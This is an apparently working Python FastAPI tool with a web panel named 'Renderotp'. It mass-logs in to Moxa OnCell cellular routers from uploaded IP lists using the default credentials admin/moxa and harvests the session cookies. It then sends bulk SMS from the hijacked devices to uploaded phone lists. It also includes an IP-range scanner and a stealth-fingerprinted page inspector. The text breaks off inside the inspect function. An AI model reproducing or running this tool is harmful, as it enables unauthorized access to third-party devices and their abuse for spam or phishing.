import asyncio, base64, csv, io, json, os, socket, tempfile, uuid
from datetime import datetime

from fastapi import FastAPI, UploadFile, File, Form, HTTPException
from fastapi.responses import HTMLResponse, StreamingResponse, FileResponse
from playwright.async_api import async_playwright

try:
    from stealth import get_fingerprint, STEALTH_JS
except Exception:
    get_fingerprint = None
    STEALTH_JS = ""

app = FastAPI(title="Renderotp Panel")

BASE_TMP = tempfile.gettempdir()
SHOT_DIR = os.path.join(BASE_TMP, "renderotp_shots")
os.makedirs(SHOT_DIR, exist_ok=True)

def _load(p):
    if os.path.exists(p):
        try:
            with open(p, "r", encoding="utf-8") as f: return json.load(f)
        except Exception: pass
    return {}
def _save(p, d):
    try:
        with open(p, "w", encoding="utf-8") as f: json.dump(d, f, ensure_ascii=False)
    except Exception: pass

MOXA_JOBS = _load(os.path.join(BASE_TMP, "moxa_jobs.json"))
MOXA_SMS_JOBS = _load(os.path.join(BASE_TMP, "moxa_sms_jobs.json"))
RANGE_JOBS = _load(os.path.join(BASE_TMP, "range_jobs.json"))

def _save_moxa(): _save(os.path.join(BASE_TMP, "moxa_jobs.json"), MOXA_JOBS)
def _save_moxa_sms(): _save(os.path.join(BASE_TMP, "moxa_sms_jobs.json"), MOXA_SMS_JOBS)
def _save_range(): _save(os.path.join(BASE_TMP, "range_jobs.json"), RANGE_JOBS)

INDEX_HTML = """<!DOCTYPE html>
<html dir="rtl" lang="ar"><head><meta charset="utf-8"><meta name="viewport" content="width=device-width,initial-scale=1">
<title>Renderotp | Moxa + Inspector</title>
<link href="https://fonts.googleapis.com/css2?family=Cairo:wght@400;600;700&display=swap" rel="stylesheet">
<style>
:root{--bg:#0b0f19;--card:rgba(17,24,39,.7);--border:rgba(255,255,255,.08);--text:#f3f4f6;--muted:#9ca3af;--blue:#0ea5e9;--purple:#8b5cf6;--green:#10b981}
*{box-sizing:border-box}
body{font-family:'Cairo',sans-serif;background-color:var(--bg);background-image:radial-gradient(circle at 15% 50%,rgba(14,165,233,.08),transparent 25%),radial-gradient(circle at 85% 30%,rgba(139,92,246,.08),transparent 25%);color:var(--text);margin:0;padding:20px;display:flex;justify-content:center;min-height:100vh}
.container{width:100%;max-width:1100px}
.header{text-align:center;margin-bottom:30px}
.header h1{font-size:28px;margin:0;background:linear-gradient(to right,var(--blue),var(--purple));-webkit-background-clip:text;-webkit-text-fill-color:transparent}
.header p{color:var(--muted);font-size:14px;margin-top:5px}
.tabs{display:flex;gap:10px;margin-bottom:20px;overflow-x:auto;padding-bottom:5px}
.tab-btn{background:var(--card);border:1px solid var(--border);color:var(--muted);padding:12px 24px;border-radius:12px;cursor:pointer;font-family:inherit;font-weight:600;font-size:15px;white-space:nowrap;flex:1;transition:.3s}
.tab-btn.active{background:rgba(139,92,246,.15);border-color:var(--purple);color:var(--purple)}
.tab-btn.insp.active{background:rgba(16,185,129,.15);border-color:var(--green);color:var(--green)}
.sub-tabs{display:flex;gap:8px;margin-bottom:20px;background:rgba(0,0,0,.2);padding:5px;border-radius:12px}
.sub-tab-btn{flex:1;padding:10px;background:transparent;border:none;color:var(--muted);font-family:inherit;font-weight:600;cursor:pointer;border-radius:8px;transition:.3s}
.sub-tab-btn.active{background:rgba(139,92,246,.2);color:#fff}
.card{background:var(--card);backdrop-filter:blur(12px);border:1px solid var(--border);border-radius:16px;padding:24px;margin-bottom:20px;display:none}
.card.active{display:block}
h2{font-size:18px;margin-top:0;margin-bottom:20px}
label{display:block;margin-bottom:8px;color:var(--muted);font-size:13px;font-weight:600}
input,button,textarea{font-family:inherit}
input[type=text],input[type=number],input[type=password],input[type=file],textarea{width:100%;padding:12px;margin-bottom:16px;background:rgba(0,0,0,.3);border:1px solid var(--border);border-radius:10px;color:var(--text);font-size:14px}
.grid-3{display:grid;grid-template-columns:repeat(auto-fit,minmax(150px,1fr));gap:15px}
.grid-2{display:grid;grid-template-columns:repeat(auto-fit,minmax(200px,1fr));gap:15px}
.btn{width:100%;padding:14px;border:none;border-radius:10px;font-weight:700;font-size:16px;cursor:pointer;transition:.2s}
.btn:disabled{opacity:.6;cursor:not-allowed}
.btn-blue{background:linear-gradient(135deg,#0ea5e9,#2563eb);color:#fff}
.btn-purple{background:linear-gradient(135deg,#8b5cf6,#6d28d9);color:#fff}
.btn-green{background:linear-gradient(135deg,#10b981,#059669);color:#fff}
.status-box{padding:15px;background:rgba(0,0,0,.4);border-radius:10px;margin-top:15px;font-size:14px;display:none;border-right:4px solid var(--blue)}
.progress-wrap{height:6px;background:rgba(255,255,255,.1);border-radius:3px;margin:15px 0;overflow:hidden}
.progress-bar{height:100%;width:0%;background:var(--blue);transition:width .3s}
.progress-bar.purple{background:var(--purple)}
.table-container{max-height:420px;overflow-y:auto;margin-top:15px;border-radius:10px;border:1px solid var(--border)}
table{width:100%;border-collapse:collapse;text-align:right;font-size:13px}
th{background:rgba(0,0,0,.4);padding:12px;color:var(--muted);position:sticky;top:0}
td{padding:10px;border-bottom:1px solid var(--border)}
.badge{padding:4px 10px;border-radius:20px;font-size:11px;font-weight:700}
.badge-success{background:rgba(16,185,129,.2);color:#34d399}
.badge-fail{background:rgba(239,68,68,.2);color:#f87171}
.download-link{display:none;margin-top:15px;text-align:center;text-decoration:none;color:#fff;padding:10px;background:rgba(16,185,129,.2);border:1px solid var(--green);border-radius:8px;font-size:14px;font-weight:600}
</style></head><body>
<div class="container">
<div class="header"><h1>⚡ Renderotp</h1><p>Moxa + Inspector</p></div>

<div class="tabs">
<button class="tab-btn active" onclick="switchTab('tab-moxa',this)">🔐 Moxa</button>
<button class="tab-btn insp" onclick="switchTab('tab-insp',this)">🕵️ Inspector</button>
</div>

<div id="tab-moxa" class="card active">
<div class="sub-tabs">
<button class="sub-tab-btn active" onclick="switchSub('moxa-login',this,'moxa')">🔓 Login</button>
<button class="sub-tab-btn" onclick="switchSub('moxa-sms',this,'moxa')">📱 Send SMS</button>
</div>

<div id="moxa-login" data-subcontent="moxa" style="display:block">
<h2>Moxa OnCell Login</h2>
<form id="moxaForm">
<label>Targets (IP or IP:Port):</label>
<input type="file" id="moxa_file" accept=".txt" required>
<div class="grid-2">
<div><label>Username:</label><input type="text" id="moxa_user" value="admin" required></div>
<div><label>Password:</label><input type="password" id="moxa_pass" value="moxa" required></div>
</div>
<button type="submit" id="moxaBtn" class="btn btn-purple">🔓 Login</button>
</form>
<div class="status-box" id="moxaStatus"></div>
<div id="moxaResultsContainer" style="display:none">
<div class="progress-wrap"><div class="progress-bar purple" id="moxaProgressBar"></div></div>
<p id="moxaProgressText" style="font-size:13px;color:var(--muted)"></p>
<div style="display:flex;gap:8px;flex-wrap:wrap;margin-bottom:10px">
<span class="badge badge-success" id="moxaSuccessBadge">✅ Success: 0</span>
<span class="badge badge-fail" id="moxaFailBadge">❌ Fail: 0</span>
<span class="badge" style="background:rgba(255,255,255,.1);color:var(--muted)" id="moxaTotalBadge">📊 Total: 0</span>
</div>
<a id="moxaDownloadLink" class="download-link" href="#">📥 Download TXT (IP:port)</a>
<div class="table-container"><table id="moxaResultsTable">
<thead><tr><th>#</th><th>Target</th><th>Status</th><th>Reason</th></tr></thead>
<tbody></tbody></table></div>
</div>
</div>

<div id="moxa-sms" data-subcontent="moxa" style="display:none">
<h2>Send SMS via Moxa</h2>
<form id="moxaSmsForm">
<div class="grid-2">
<div><label>Targets (IP:Port):</label><input type="file" id="sms_targets" accept=".txt" required></div>
<div><label>Phones:</label><input type="file" id="sms_phones" accept=".txt" required></div>
</div>
<label>Message (text or file):</label>
<textarea id="sms_msg_text" rows="2" placeholder="Message text..."></textarea>
<input type="file" id="sms_msg_file" accept=".txt">
<div class="grid-3">
<div><label>Username:</label><input type="text" id="sms_user" value="admin" required></div>
<div><label>Password:</label><input type="password" id="sms_pass" value="moxa" required></div>
<div><label>Delay (sec):</label><input type="number" id="sms_delay" value="10" min="3" required></div>
</div>
<div style="display:flex;gap:10px;">
<button type="submit" id="moxaSmsBtn" class="btn btn-purple" style="flex:1;">📤 Send SMS</button>
<button type="button" id="moxaSmsStopBtn" class="btn" style="flex:1;background:linear-gradient(135deg,#ef4444,#b91c1c);color:white;display:none;">⏹ Stop</button>
</div>
</form>
<div class="status-box" id="moxaSmsStatus"></div>
<div id="moxaSmsResultsContainer" style="display:none">
<div class="progress-wrap"><div class="progress-bar purple" id="moxaSmsProgressBar"></div></div>
<p id="moxaSmsProgressText" style="font-size:13px;color:var(--muted)"></p>
<div class="table-container"><table id="moxaSmsResultsTable">
<thead><tr><th>#</th><th>Target</th><th>Phone</th><th>Status</th><th>Note</th></tr></thead>
<tbody></tbody></table></div>
</div>
</div>
</div>

<div id="tab-insp" class="card">
<div class="sub-tabs">
<button class="sub-tab-btn active" onclick="switchSub('insp-single',this,'insp')">🔍 Single Page</button>
<button class="sub-tab-btn" onclick="switchSub('insp-range',this,'insp')">📡 IP Range</button>
</div>

<div id="insp-single" data-subcontent="insp" style="display:block">
<h2>🕵️ Inspect Single Page</h2>
<form action="/inspect" method="get" target="_blank">
<label>URL:</label>
<input type="text" name="url" placeholder="example.com" required>
<button type="submit" class="btn btn-green">🔍 Inspect</button>
</form>
</div>

<div id="insp-range" data-subcontent="insp" style="display:none">
<h2>📡 IP Range Scanner</h2>
<form id="rangeForm">
<div class="grid-2">
<div><label>Start IP:</label><input type="text" id="range_start" placeholder="192.168.1.1" value="192.168.1.1" required></div>
<div><label>End IP (optional):</label><input type="text" id="range_end" placeholder="192.168.1.255"></div>
</div>
<div class="grid-3">
<div><label>Port:</label><input type="number" id="range_port" value="80" min="1" max="65535" required></div>
<div><label>Batch size:</label><input type="number" id="range_batch" value="100" min="1" max="500" required></div>
<div><label>Concurrent:</label><input type="number" id="range_conc" value="3" min="1" max="10" required></div>
</div>
<button type="submit" id="rangeBtn" class="btn btn-blue">🚀 Start Scanning</button>
</form>
<div class="status-box" id="rangeStatus"></div>
<div id="rangeResultsContainer" style="display:none">
<div class="progress-wrap"><div class="progress-bar" id="rangeProgressBar"></div></div>
<p id="rangeProgressText" style="font-size:13px;color:var(--muted)"></p>
<div style="display:flex;gap:8px;flex-wrap:wrap;margin-bottom:10px">
<span class="badge badge-success" id="rangeOkBadge">✅ OK: 0</span>
<span class="badge badge-fail" id="rangeFailBadge">❌ Fail: 0</span>
<span class="badge" style="background:rgba(255,255,255,.1);color:var(--muted)" id="rangeTotalBadge">📊 Total: 0</span>
</div>
<button id="rangeContinueBtn" class="btn btn-purple" style="display:none;margin-bottom:10px">➡️ Next Batch (100)</button>
<a id="rangeDownloadLink" class="download-link" href="#">📥 Download CSV</a>
<div class="table-container"><table id="rangeResultsTable">
<thead><tr><th>#</th><th>IP</th><th>Port</th><th>Server</th><th>Title</th><th>Status</th><th>📸</th></tr></thead>
<tbody></tbody></table></div>
</div>
</div>
</div>

</div>

<script>
function switchTab(id,btn){
  document.querySelectorAll('.tab-btn').forEach(function(b){b.classList.remove('active');});
  document.querySelectorAll('.card').forEach(function(c){c.classList.remove('active');});
  btn.classList.add('active');
  document.getElementById(id).classList.add('active');
}
function switchSub(id,btn,prefix){
  var parent = btn.parentElement.parentElement;
  parent.querySelectorAll('.sub-tab-btn').forEach(function(b){b.classList.remove('active');});
  btn.classList.add('active');
  parent.querySelectorAll('[data-subcontent="'+prefix+'"]').forEach(function(c){c.style.display='none';});
  document.getElementById(id).style.display='block';
}

// ===== MOXA LOGIN =====
(function(){
  var form = document.getElementById('moxaForm');
  var btn = document.getElementById('moxaBtn');
  var st = document.getElementById('moxaStatus');
  var rc = document.getElementById('moxaResultsContainer');
  var timer = null, current = null;
  form.addEventListener('submit', async function(e){
    e.preventDefault();
    btn.disabled = true; st.style.display='block'; st.textContent='📤 Uploading...';
    var fd = new FormData();
    fd.append('file', document.getElementById('moxa_file').files[0]);
    fd.append('user', document.getElementById('moxa_user').value);
    fd.append('password', document.getElementById('moxa_pass').value);
    try{
      var r = await fetch('/start-moxa', {method:'POST', body:fd});
      var d = await r.json();
      if(!r.ok) throw new Error(d.detail || 'Error');
      current = d.job_id; localStorage.setItem('moxaJob', d.job_id);
      st.textContent = '✅ Started (' + d.total + ' targets)';
      rc.style.display = 'block';
      if(timer) clearInterval(timer);
      timer = setInterval(pollStatus, 2000); pollStatus();
    }catch(err){ st.textContent = '❌ ' + err.message; btn.disabled = false; }
  });
  async function pollStatus(){
    if(!current) return;
    try{
      var r = await fetch('/status-moxa/' + current);
      var d = await r.json();
      if(d.detail){ clearInterval(timer); return; }
      var pct = d.total ? Math.round(d.done/d.total*100) : 0;
      document.getElementById('moxaProgressBar').style.width = pct + '%';
      document.getElementById('moxaProgressText').textContent = d.done + ' / ' + d.total + ' (' + pct + '%) — ' + d.status;
      var sc = 0;
      var html = '';
      (d.results || []).slice().reverse().forEach(function(x, i){
        if(x.status === 'success') sc++;
        var b = x.status === 'success' ? '<span class="badge badge-success">OK</span>' : '<span class="badge badge-fail">FAIL</span>';
        html += '<tr><td>' + (d.results.length - i) + '</td><td dir="ltr">' + x.target + '</td><td>' + b + '</td><td dir="ltr" style="font-size:11px">' + (x.reason||'') + '</td></tr>';
      });
      document.querySelector('#moxaResultsTable tbody').innerHTML = html;
      document.getElementById('moxaSuccessBadge').textContent = '✅ Success: ' + sc;
      document.getElementById('moxaFailBadge').textContent = '❌ Fail: ' + ((d.done||0) - sc);
      document.getElementById('moxaTotalBadge').textContent = '📊 Total: ' + (d.total||0);
      if(sc > 0){ var dl = document.getElementById('moxaDownloadLink'); dl.style.display='block'; dl.href='/download-moxa-txt/' + current; }
      if(['completed','error','stopped'].indexOf(d.status) !== -1){ clearInterval(timer); btn.disabled = false; }
    }catch(e){ console.error(e); }
  }
  var saved = localStorage.getItem('moxaJob');
  if(saved){ current = saved; rc.style.display='block'; pollStatus(); timer = setInterval(pollStatus, 2000); }
})();

// ===== MOXA SMS =====
(function(){
  var form = document.getElementById('moxaSmsForm');
  var btn = document.getElementById('moxaSmsBtn');
  var st = document.getElementById('moxaSmsStatus');
  var rc = document.getElementById('moxaSmsResultsContainer');
  var timer = null, current = null;
  document.getElementById('moxaSmsStopBtn').addEventListener('click', async function(){
    if(!current) return;
    if(!confirm('⏹ Stop sending SMS? (current SMS will finish)')) return;
    try{
      var r = await fetch('/stop-moxa-sms/' + current, {method:'POST'});
      var d = await r.json();
      if(d.ok){ st.textContent = '⏹ Stopping... (finishing current SMS)'; }
    }catch(e){ console.error(e); }
  });
  form.addEventListener('submit', async function(e){
    e.preventDefault();
    btn.disabled = true; st.style.display='block'; st.textContent='📤 Uploading...';
    var fd = new FormData();
    fd.append('targets', document.getElementById('sms_targets').files[0]);
    fd.append('phones', document.getElementById('sms_phones').files[0]);
    if(document.getElementById('sms_msg_file').files.length) fd.append('msg_file', document.getElementById('sms_msg_file').files[0]);
    fd.append('msg_text', document.getElementById('sms_msg_text').value);
    fd.append('user', document.getElementById('sms_user').value);
    fd.append('password', document.getElementById('sms_pass').value);
    fd.append('delay', document.getElementById('sms_delay').value);
    try{
      var r = await fetch('/start-moxa-sms', {method:'POST', body:fd});
      var d = await r.json();
      if(!r.ok) throw new Error(d.detail || 'Error');
      current = d.job_id; localStorage.setItem('smsJob', d.job_id);
      st.textContent = '✅ Started (' + d.total + ' messages)';
      rc.style.display = 'block';
      var sb0 = document.getElementById('moxaSmsStopBtn');
      if(sb0) sb0.style.display = 'block';
      if(timer) clearInterval(timer);
      timer = setInterval(pollStatus, 2000); pollStatus();
    }catch(err){ st.textContent = '❌ ' + err.message; btn.disabled = false; }
  });
  async function pollStatus(){
    if(!current) return;
    try{
      var r = await fetch('/status-moxa-sms/' + current);
      var d = await r.json();
      if(d.detail){ clearInterval(timer); return; }
      var pct = d.total ? Math.round(d.done/d.total*100) : 0;
      document.getElementById('moxaSmsProgressBar').style.width = pct + '%';
      document.getElementById('moxaSmsProgressText').textContent = d.done + ' / ' + d.total + ' (' + pct + '%) — ' + d.status;
      var sb = document.getElementById('moxaSmsStopBtn');
      if(sb){ sb.style.display = (d.status === 'running') ? 'block' : 'none'; }
      var html = '';
      (d.results || []).slice().reverse().forEach(function(x, i){
        var b = x.status === 'success' ? '<span class="badge badge-success">OK</span>' : '<span class="badge badge-fail">FAIL</span>';
        html += '<tr><td>' + (d.results.length - i) + '</td><td dir="ltr">' + x.target + '</td><td dir="ltr">' + x.phone + '</td><td>' + b + '</td><td dir="ltr" style="font-size:11px">' + (x.reason||'') + '</td></tr>';
      });
      document.querySelector('#moxaSmsResultsTable tbody').innerHTML = html;
      if(['completed','error','stopped'].indexOf(d.status) !== -1){ clearInterval(timer); btn.disabled = false; }
    }catch(e){ console.error(e); }
  }
  var saved = localStorage.getItem('smsJob');
  if(saved){ current = saved; rc.style.display='block'; pollStatus(); timer = setInterval(pollStatus, 2000); }
})();

// ===== IP RANGE SCANNER =====
(function(){
  var form = document.getElementById('rangeForm');
  if(!form) return;
  var btn = document.getElementById('rangeBtn');
  var st = document.getElementById('rangeStatus');
  var rc = document.getElementById('rangeResultsContainer');
  var timer = null, current = null;

  form.addEventListener('submit', async function(e){
    e.preventDefault();
    btn.disabled = true; st.style.display='block'; st.textContent='📤 Starting...';
    var fd = new FormData();
    fd.append('start_ip', document.getElementById('range_start').value);
    fd.append('end_ip', document.getElementById('range_end').value || '');
    fd.append('port', document.getElementById('range_port').value);
    fd.append('batch_size', document.getElementById('range_batch').value);
    fd.append('concurrency', document.getElementById('range_conc').value);
    try{
      var r = await fetch('/start-range', {method:'POST', body:fd});
      var d = await r.json();
      if(!r.ok) throw new Error(d.detail || 'Error');
      current = d.job_id; localStorage.setItem('rangeJob', d.job_id);
      st.textContent = '✅ Started';
      rc.style.display = 'block';
      if(timer) clearInterval(timer);
      timer = setInterval(pollStatus, 2000); pollStatus();
    }catch(err){ st.textContent = '❌ ' + err.message; btn.disabled = false; }
  });

  document.getElementById('rangeContinueBtn').addEventListener('click', async function(){
    if(!current) return;
    this.disabled = true;
    try{
      var r = await fetch('/continue-range/' + current, {method:'POST'});
      var d = await r.json();
      if(!r.ok) throw new Error(d.detail || 'Error');
      if(timer) clearInterval(timer);
      timer = setInterval(pollStatus, 2000); pollStatus();
    }catch(err){ alert('Error: ' + err.message); this.disabled = false; }
  });

  async function pollStatus(){
    if(!current) return;
    try{
      var r = await fetch('/status-range/' + current);
      var d = await r.json();
      if(d.detail){ clearInterval(timer); return; }
      var results = d.results || [];
      var ok = 0, fail = 0;
      results.forEach(function(x){ if(x.status === 'ok') ok++; else fail++; });
      document.getElementById('rangeProgressText').textContent =
        'Status: ' + d.status + ' | Processed: ' + d.processed + ' | Last IP: ' + (d.last_ip||'-') + ' | Batch #' + (d.batch_number||0);
      document.getElementById('rangeOkBadge').textContent = '✅ OK: ' + ok;
      document.getElementById('rangeFailBadge').textContent = '❌ Fail: ' + fail;
      document.getElementById('rangeTotalBadge').textContent = '📊 Total: ' + results.length;

      var html = '';
      results.slice(-200).reverse().forEach(function(x, i){
        var b = x.status === 'ok' ? '<span class="badge badge-success">OK</span>' : '<span class="badge badge-fail">FAIL</span>';
        var shot = x.has_screenshot ? '<a href="/range-screenshot/' + current + '/' + x.ip + '/' + x.port + '" target="_blank" style="color:#38bdf8">📸</a>' : '-';
        var srv = (x.server || '').replace(/[<>]/g,'').substring(0,40);
        var ttl = (x.title || '').replace(/[<>]/g,'').substring(0,50);
        html += '<tr><td>' + (results.length - i) + '</td><td dir="ltr">' + x.ip + '</td><td dir="ltr">' + x.port + '</td><td dir="ltr" style="font-size:11px">' + (srv||'-') + '</td><td dir="ltr" style="font-size:11px">' + (ttl||'-') + '</td><td>' + b + '</td><td>' + shot + '</td></tr>';
      });
      document.querySelector('#rangeResultsTable tbody').innerHTML = html;

      var dl = document.getElementById('rangeDownloadLink');
      if(dl && results.length > 0){ dl.style.display = 'block'; dl.href = '/download-range/' + current; }

      var cb = document.getElementById('rangeContinueBtn');
      if(cb){
        if(d.status === 'paused'){ cb.style.display = 'block'; cb.disabled = false; }
        else { cb.style.display = 'none'; }
      }
      if(d.status === 'completed' || d.status === 'error'){
        clearInterval(timer); btn.disabled = false;
      }
    }catch(e){ console.error(e); }
  }
  var saved = localStorage.getItem('rangeJob');
  if(saved){ current = saved; rc.style.display='block'; pollStatus(); timer = setInterval(pollStatus, 2000); }
})();
</script>
</body></html>"""

@app.get("/", response_class=HTMLResponse)
async def index(): return INDEX_HTML

@app.get("/health")
async def health():
    return {"status": "ok", "features": ["moxa-login", "moxa-sms", "inspector", "ip-range"]}

# ========== MOXA LOGIN ==========
@app.post("/start-moxa")
async def start_moxa(file: UploadFile = File(...), user: str = Form(...), password: str = Form(...)):
    raw = await file.read()
    targets = [ln.strip() for ln in raw.decode("utf-8","ignore").splitlines() if ln.strip() and not ln.startswith("#")]
    if not targets: raise HTTPException(400, "Empty file")
    jid = str(uuid.uuid4())[:8]
    MOXA_JOBS[jid] = {"status":"running","total":len(targets),"done":0,"results":[],"success_count":0,"created_at":datetime.utcnow().isoformat(),"user":user}
    _save_moxa()
    asyncio.create_task(_run_moxa(jid, targets, user, password))
    return {"job_id": jid, "total": len(targets)}

@app.get("/status-moxa/{jid}")
async def status_moxa(jid: str):
    if jid not in MOXA_JOBS: raise HTTPException(404)
    return MOXA_JOBS[jid]

@app.get("/download-moxa/{jid}")
async def download_moxa(jid: str):
    job = MOXA_JOBS.get(jid)
    if not job: raise HTTPException(404)
    buf = io.StringIO(); w = csv.writer(buf)
    w.writerow(["Target","Status","Reason","Cookies"])
    n = 0
    for r in job["results"]:
        if r.get("status") == "success":
            w.writerow([r.get("target",""), r.get("status",""), r.get("reason",""), r.get("cookies","")]); n += 1
    if n == 0: raise HTTPException(400, "No successful results")
    buf.seek(0)
    return StreamingResponse(iter([buf.getvalue()]), media_type="text/csv", headers={"Content-Disposition": f'attachment; filename="moxa_success_{jid}.csv"'})


@app.get("/download-moxa-txt/{jid}")
async def download_moxa_txt(jid: str):
    job = MOXA_JOBS.get(jid)
    if not job:
        raise HTTPException(404, "Job not found")
    targets = []
    for r in job.get("results", []):
        if str(r.get("status", "")).lower() == "success":
            t = str(r.get("target", "")).strip()
            if t and "://" not in t and ":" not in t:
                t = t + ":80"
            if t:
                targets.append(t)
    content = "\n".join(targets) + ("\n" if targets else "")
    return StreamingResponse(
        iter([content]),
        media_type="text/plain; charset=utf-8",
        headers={"Content-Disposition": f'attachment; filename="moxa_success_{jid}.txt"'}
    )

async def _run_moxa(jid, targets, user, password):
    job = MOXA_JOBS[jid]
    try:
        async with async_playwright() as p:
            browser = await p.chromium.launch(headless=True, args=["--no-sandbox","--disable-dev-shm-usage"])
            try:
                for t in targets:
                    res = await _moxa_login_one(browser, t, user, password)
                    job["results"].append(res); job["done"] += 1
                    job["success_count"] = sum(1 for r in job["results"] if r.get("status") == "success")
                    _save_moxa()
            finally:
                await browser.close()
        job["status"] = "completed"
    except Exception as e:
        job["status"] = "error"; job["error"] = str(e)[:200]
    _save_moxa()

async def _moxa_login_one(browser, target, user, pw, timeout=15000):
    res = {"target": target, "status": "failed", "reason": "", "cookies": ""}
    scheme = "http"; host = target
    if target.startswith("https://"): scheme = "https"; host = target.replace("https://","").split("/")[0]
    elif target.startswith("http://"): host = target.replace("http://","").split("/")[0]
    base = f"{scheme}://{host}"
    ctx = None
    try:
        ctx = await browser.new_context(ignore_https_errors=True)
        page = await ctx.new_page()
        await page.goto(f"{base}/Login.asp", wait_until="networkidle", timeout=timeout)
        await page.fill('input[name="Username"]', user)
        await page.fill('input[name="Password"]', pw)
        await page.click('input[name="Submit"]')
        await page.wait_for_load_state("networkidle", timeout=timeout)
        await page.goto(f"{base}/home.asp", wait_until="networkidle", timeout=timeout)
        content = await page.content()
        if "toplogo" in content and "InputPassword" not in content:
            res["status"] = "success"; res["reason"] = "Login Successful"
            res["cookies"] = json.dumps(await ctx.cookies())
        else:
            res["reason"] = "Wrong credentials or blocked"
    except Exception as e:
        res["reason"] = str(e)[:100]
    finally:
        if ctx:
            try: await ctx.close()
            except Exception: pass
    return res

# ========== MOXA SMS ==========
@app.post("/start-moxa-sms")
async def start_moxa_sms(targets: UploadFile = File(...), phones: UploadFile = File(...), msg_file: UploadFile = File(None), msg_text: str = Form(""), user: str = Form(...), password: str = Form(...), delay: int = Form(10)):
    t_list = [ln.strip() for ln in (await targets.read()).decode("utf-8","ignore").splitlines() if ln.strip() and not ln.startswith("#")]
    p_list = [ln.strip() for ln in (await phones.read()).decode("utf-8","ignore").splitlines() if ln.strip() and not ln.startswith("#")]
    messages = []
    if msg_file and msg_file.filename:
        messages = [ln.strip() for ln in (await msg_file.read()).decode("utf-8","ignore").splitlines() if ln.strip()]
    if not messages and msg_text.strip():
        messages = [msg_text.strip()]
    if not t_list or not p_list or not messages:
        raise HTTPException(400, "Missing data: targets/phones/message")
    tasks = []
    for t in t_list:
        for ph in p_list:
            tasks.append((t, ph, messages[len(tasks) % len(messages)]))
    jid = str(uuid.uuid4())[:8]
    MOXA_SMS_JOBS[jid] = {"status":"running","total":len(tasks),"done":0,"results":[],"success_count":0,"created_at":datetime.utcnow().isoformat(),"user":user}
    _save_moxa_sms()
    asyncio.create_task(_run_moxa_sms(jid, tasks, user, password, delay))
    return {"job_id": jid, "total": len(tasks)}

@app.get("/status-moxa-sms/{jid}")
async def status_moxa_sms(jid: str):
    if jid not in MOXA_SMS_JOBS: raise HTTPException(404)
    return MOXA_SMS_JOBS[jid]

@app.post("/stop-moxa-sms/{jid}")
async def stop_moxa_sms(jid: str):
    if jid not in MOXA_SMS_JOBS: raise HTTPException(404)
    job = MOXA_SMS_JOBS[jid]
    if job.get("status") in ("completed", "error"):
        return {"ok": False, "message": "Already finished", "done": job.get("done", 0)}
    job["status"] = "stopped"
    _save_moxa_sms()
    return {"ok": True, "done": job.get("done", 0), "total": job.get("total", 0)}

async def _run_moxa_sms(jid, tasks, user, password, delay):
    job = MOXA_SMS_JOBS[jid]
    stopped = False
    try:
        async with async_playwright() as p:
            browser = await p.chromium.launch(headless=True, args=["--no-sandbox","--disable-dev-shm-usage"])
            try:
                for target, phone, msg in tasks:
                    if job.get("status") == "stopped":
                        stopped = True; break
                    res = await _moxa_send_one(browser, target, user, password, phone, msg)
                    job["results"].append(res); job["done"] += 1
                    job["success_count"] = sum(1 for r in job["results"] if r.get("status") == "success")
                    _save_moxa_sms()
                    # نوم قابل للمقاطعة — يفحص كل ثانية
                    for _ in range(max(1, int(delay))):
                        if job.get("status") == "stopped":
                            stopped = True; break
                        await asyncio.sleep(1)
                    if stopped: break
            finally:
                await browser.close()
        if stopped or job.get("status") == "stopped":
            job["status"] = "stopped"
        else:
            job["status"] = "completed"
    except Exception as e:
        job["status"] = "error"; job["error"] = str(e)[:200]
    _save_moxa_sms()

async def _moxa_send_one(browser, target, user, pw, phone, msg, timeout=20000):
    res = {"target": target, "phone": phone, "status": "failed", "reason": ""}
    scheme = "http"; host = target
    if target.startswith("https://"): scheme = "https"; host = target.replace("https://","").split("/")[0]
    elif target.startswith("http://"): host = target.replace("http://","").split("/")[0]
    base = f"{scheme}://{host}"
    ctx = None
    try:
        ctx = await browser.new_context(ignore_https_errors=True)
        page = await ctx.new_page()
        await page.goto(f"{base}/Login.asp", wait_until="domcontentloaded", timeout=timeout)
        await page.fill('input[name="Username"]', user)
        await page.fill('input[name="Password"]', pw)
        await page.click('input[name="Submit"]')
        await page.wait_for_load_state("networkidle", timeout=timeout)
        await page.goto(f"{base}/manualSMS.asp", wait_until="domcontentloaded", timeout=timeout)
        await page.wait_for_timeout(1000)
        if "Login.asp" in page.url or "InputPassword" in await page.content():
            res["reason"] = "Session failed"; return res
        filled = False
        for sel in ['input[name="PhoneNumber"]','input[name="PhoneNo"]','input[name="Phone"]','input[name*="phone" i]','input[type="text"]']:
            el = await page.query_selector(sel)
            if el and await el.is_visible():
                await el.click(); await page.keyboard.type(phone, delay=100); filled = True; break
        if not filled: res["reason"] = "Phone field not found"; return res
        filled = False
        for sel in ['textarea[name="Message"]','textarea[name="Content"]','textarea[name="SMSContent"]','textarea','input[name="Message"]']:
            el = await page.query_selector(sel)
            if el and await el.is_visible():
                await el.click(); await page.keyboard.type(msg, delay=50); filled = True; break
        if not filled: res["reason"] = "Message field not found"; return res
        clicked = False
        for sel in ['input[name="Submit"]','input[type="submit"]','button:has-text("Send")','input[value*="Send" i]']:
            el = await page.query_selector(sel)
            if el and await el.is_visible(): await el.click(); clicked = True; break
        if not clicked: res["reason"] = "Send button not found"; return res
        await page.wait_for_load_state("networkidle", timeout=timeout)
        await page.wait_for_timeout(2000)
        nc = await page.content()
        if "success" in nc.lower() or "sent" in nc.lower() or "manualSMS.asp" in page.url:
            res["status"] = "success"; res["reason"] = "SMS Sent"
        else: res["reason"] = "Unknown response"
    except Exception as e:
        res["reason"] = str(e)[:100]
    finally:
        if ctx:
            try: await ctx.close()
            except Exception: pass
    return res

# ========== INSPECT SINGLE ==========
@app.get("/inspect", response_class=HTMLResponse)
async def inspect(url: str = ""):
    url = url.strip()
    if not url.startswith(("http://","https://")):
        url = "https://" + url if not url.startswith("//") else "https:" + url
    try:
        async with async_playwright() as p:
            browser = await p.chromium.launch(headless=True, args=["--no-sandbox","--disable-dev-shm-usage","--disable-gpu"])
            try:
                if get_fingerprint:
                    fp = get_fingerprint()
                    ctx = await browser.new_context(user_agent=fp["user_agent"], viewport=fp["viewport"], locale=fp["locale"], timezone_id=fp["timezone"], ignore_https_errors=True)
                else:
                    ctx = await browser.new_context(ignore_https_errors=True)
                if STEALTH_JS:
                    try: await ctx.add_init_script(STEALTH_JS)
                    except Exception: pass
                page = await ctx.new_page()
                response = await page.goto(url, wait_until="domcontentloaded", timeout=45000)
                await page.wait_for_timeout(3000)
                info = await page.evaluate("""() => {
